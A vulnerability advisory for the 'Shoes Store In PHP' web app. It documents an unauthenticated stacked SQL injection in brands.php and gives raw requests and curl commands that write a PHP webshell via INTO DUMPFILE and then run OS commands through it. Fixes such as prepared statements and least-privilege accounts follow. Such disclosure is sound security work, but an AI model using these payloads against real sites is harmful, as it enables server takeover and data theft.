# Shoes Store In PHP — `brands.php` Stacked SQL Injection (`_serial`) leading to RCE

| | |
|---|---|
| Product | Shoes Store In PHP v1.0 |
| Vendor | https://code-projects.org/ |
| Download | https://code-projects.org/shoes-store-in-php-css-js-and-mysql-free-download/ |
| Vulnerability | SQL Injection (UPDATE-type, stacked queries) → `INTO DUMPFILE` → **RCE** |
| CWE | CWE-89 |
| Authentication | none required |
| CVSS 3.1 | **9.8 Critical** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |

## Affected files

- `brands.php` — unauthenticated entry point, POST parameters `_serial` and `_description`
- `brandsclass.php` — `update()` sink at lines 30–36 (`$sql` at line 34, `query()` at line 35)

## Root cause

Both POST fields are concatenated directly into a single-quoted `UPDATE` statement:

```php
/* brands.php:12-15 */
if(isset($_POST['_serial'])&& isset($_POST['_description']))
{
     $a = $brand->update($_POST['_serial'], $_POST['_description']);
     $brand->slider($a[0]['description'], $a[1]['description'],$a[2]['description'],$a[3]['description']);
}

/* brandsclass.php:30-36 */
public function update($serial="", $description=""){
    $conn = new dbClass();
    $conn->connect();

    $sql  = "UPDATE brands SET description = '$description' WHERE serial = '$serial'";
    $conn->getConnection()->query($sql);
    ...
}
```

- `_serial` and `_description` are taken from `$_POST` with no escaping, type check, or prepared statement.
- `brandsclass.php` executes the SQL with `PDO::query()`.
- `dbClass.php` sets only `PDO::ATTR_ERRMODE` and `PDO::ATTR_DEFAULT_FETCH_MODE`; it does **not** set `PDO::MYSQL_ATTR_MULTI_STATEMENTS => false`. Multi-statement queries are left at the PDO MySQL default (enabled in the tested environment).
- The DB account is `root` with the `FILE` privilege and `secure_file_priv` is empty (as established in the original SQLi report), so an injected second statement can use `SELECT ... INTO DUMPFILE` to write a PHP webshell into the web root.
- No authentication is required.

`_description` is also injectable. This PoC injects through `_serial` instead, because it lets the original `UPDATE` be turned into a harmless no-op while the stacked `SELECT ... INTO DUMPFILE` runs.

<img width="1342" height="664" alt="image-20261225165606222" src="https://github.com/user-attachments/assets/cf202566-23de-4a1c-a622-4a9d9b90049a" />

## Injection structure

Template after interpolation:

```sql
UPDATE brands SET description = '$description' WHERE serial = '$serial'
```

PoC values:

- `_serial` = `' AND 1=0; SELECT '<?php system($_GET["c"]); ?>' INTO DUMPFILE 'D:/phpstudy_pro/WWW/Shoes_Store_IN_PHP/poc_brands_cmd.php'; -- `
- `_description` = `x`

Full SQL received by MySQL:

```sql
UPDATE brands SET description = 'x' WHERE serial = '' AND 1=0;
SELECT '<?php system($_GET["c"]); ?>' INTO DUMPFILE 'D:/phpstudy_pro/WWW/Shoes_Store_IN_PHP/poc_brands_cmd.php';
-- '
```

- The first statement matches no rows (`serial = '' AND 1=0`), so existing `brands` records are not modified.
- `-- ` comments out the trailing quote left by the original template.
- `INTO DUMPFILE` writes exactly the injected PHP code (no column separators or row formatting), producing a clean webshell.

Adjust `D:/phpstudy_pro/WWW/Shoes_Store_IN_PHP/` if the deployment uses another web-root path. The target filename must not already exist, otherwise `INTO DUMPFILE` fails; use a fresh name or remove an old file first.

## POC

### 1. Write the webshell (stacked `SELECT ... INTO DUMPFILE`)

Raw request (body is URL-encoded; target path is the phpStudy web root from the original POC):

```http
POST /brands.php HTTP/1.1
Host: shoesstore
Content-Type: application/x-www-form-urlencoded

_serial=%27%20AND%201%3D0%3B%20SELECT%20%27%3C%3Fphp%20system(%24_GET%5B%22c%22%5D)%3B%20%3F%3E%27%20INTO%20DUMPFILE%20%27D%3A%2Fphpstudy_pro%2FWWW%2FShoes_Store_IN_PHP%2Fpoc_brands_cmd.php%27%3B%20--%20&_description=x
```

Equivalent cURL (bash syntax):

```bash
curl -sS "http://shoesstore/brands.php" \
  --data-urlencode "_serial=' AND 1=0; SELECT '<?php system(\$_GET[\"c\"]); ?>' INTO DUMPFILE 'D:/phpstudy_pro/WWW/Shoes_Store_IN_PHP/poc_brands_cmd.php'; -- " \
  --data-urlencode "_description=x"
```

Windows PowerShell 5.1 / PowerShell 7 — use `curl.exe` (in Windows PowerShell, `curl` is an alias for `Invoke-WebRequest`) and put the command on one line. The body is the same pre-encoded value as the raw request above, so no `\` line continuations are needed. (Paste this into PowerShell, not `cmd.exe`: `cmd.exe` expands `%...%` sequences in the pre-encoded body.)

```powershell
curl.exe -sS -i "http://shoesstore/brands.php" -H "Content-Type: application/x-www-form-urlencoded" --data-raw "_serial=%27%20AND%201%3D0%3B%20SELECT%20%27%3C%3Fphp%20system(%24_GET%5B%22c%22%5D)%3B%20%3F%3E%27%20INTO%20DUMPFILE%20%27D%3A%2Fphpstudy_pro%2FWWW%2FShoes_Store_IN_PHP%2Fpoc_brands_cmd.php%27%3B%20--%20&_description=x"
```

The webshell written is:

```php
<?php system($_GET["c"]); ?>
```

### 2. Execute a command

```http
GET /poc_brands_cmd.php?c=whoami HTTP/1.1
Host: shoesstore
```

```bash
curl -sS "http://shoesstore/poc_brands_cmd.php?c=whoami"
# or, for a visible marker:
curl -sS "http://shoesstore/poc_brands_cmd.php?c=echo%20RCE_OK"
```

PowerShell 5.1 / PowerShell 7 equivalent:

```powershell
curl.exe -sS "http://shoesstore/poc_brands_cmd.php?c=whoami"
curl.exe -sS "http://shoesstore/poc_brands_cmd.php?c=echo%20RCE_OK"
```

<img width="979" height="422" alt="image-20261225165342275" src="https://github.com/user-attachments/assets/c07467c9-2034-499a-866c-06b8f34970c5" />

## Verified evidence

Dynamic verification was performed against an **isolated copy of the reviewed source** (same files as the download; no changes to the original `D:\phpstudy_pro` instance). The replica used phpStudy's PHP 7.4.3 NTS (`pdo_mysql`) and MySQL 5.7.26-log, DB user `root@localhost`, and `secure_file_priv` empty. Its web root was a temporary directory instead of the `D:/phpstudy_pro/WWW/Shoes_Store_IN_PHP/` path shown in the PoC above; only the `INTO DUMPFILE` path differs.

| Check | Observed result |
|---|---|
| `POST /brands.php` with the stacked payload | HTTP 200; `brands.php` page rendered normally afterwards (the normal `SELECT * FROM brands` still executed) |
| SQL general log | Received `UPDATE brands SET description = 'x' WHERE serial = '' AND 1=0;` followed by `SELECT '<?php system($_GET["c"]); ?>' INTO DUMPFILE '.../poc_brands_cmd2.php';`, then the application's `SELECT * FROM brands` |
| Webshell file on disk | Created; exact content `<?php system($_GET["c"]); ?>` (28 bytes) |
| `GET /poc_brands_cmd.php?c=echo%20S1_RCE_OK` | `S1_RCE_OK` |
| `GET /poc_brands_cmd.php?c=whoami` | Command executed successfully; output redacted as `desktop-2c332sc\16548` |
| Data integrity | `brands` still contains its 4 original rows unchanged; `shoes` = 4 rows, `store` = 4 rows |

Sample general-log excerpt from the verification run (isolated web root):

```text
UPDATE brands SET description = 'x' WHERE serial = '' AND 1=0;
SELECT '<?php system($_GET["c"]); ?>' INTO DUMPFILE '<ISOLATED_WEBROOT>/poc_brands_cmd2.php';
SELECT * FROM brands
```

## Impact

- Unauthenticated attacker can execute arbitrary stacked SQL statements against the application's MySQL connection.
- With the existing DB configuration (`root`, `FILE`, empty `secure_file_priv`), the attacker writes a PHP webshell into the web root and executes OS commands as the web-server account.
- Full DB read/write; no credentials or user interaction are required.

## Remediation

- Replace the string-built `UPDATE` in `brandsclass::update()` with a parameterized prepared statement, e.g. `UPDATE brands SET description = ? WHERE serial = ?` with `bindValue()`/`execute()`; do the same for every other raw SQL string in the project.
- Validate `_serial` and `_description` on the server (length, type, allowlist); escape output before rendering.
- Set `PDO::MYSQL_ATTR_MULTI_STATEMENTS => false` and `PDO::ATTR_EMULATE_PREPARES => false` in `dbClass.php` as defense in depth.
- Revoke `FILE` from the application DB user, replace `root` with a least-privilege account and a strong password, and set `secure_file_priv` to a directory outside the web root.
- Remove write permission on the web-root files for the web-server/DB service accounts; disable `display_errors` in production and log exceptions privately.
- Add authentication/authorization and CSRF protection to all state-changing endpoints.

## References

- https://code-projects.org/shoes-store-in-php-css-js-and-mysql-free-download/
- OWASP Top 10 2021 — A03:2021 Injection
- CWE-89: Improper Neutralization of Special Elements used in an SQL Command
- MySQL 5.7 Reference Manual — `SELECT ... INTO OUTFILE/DUMPFILE`; PDO MySQL `PDO::MYSQL_ATTR_MULTI_STATEMENTS`
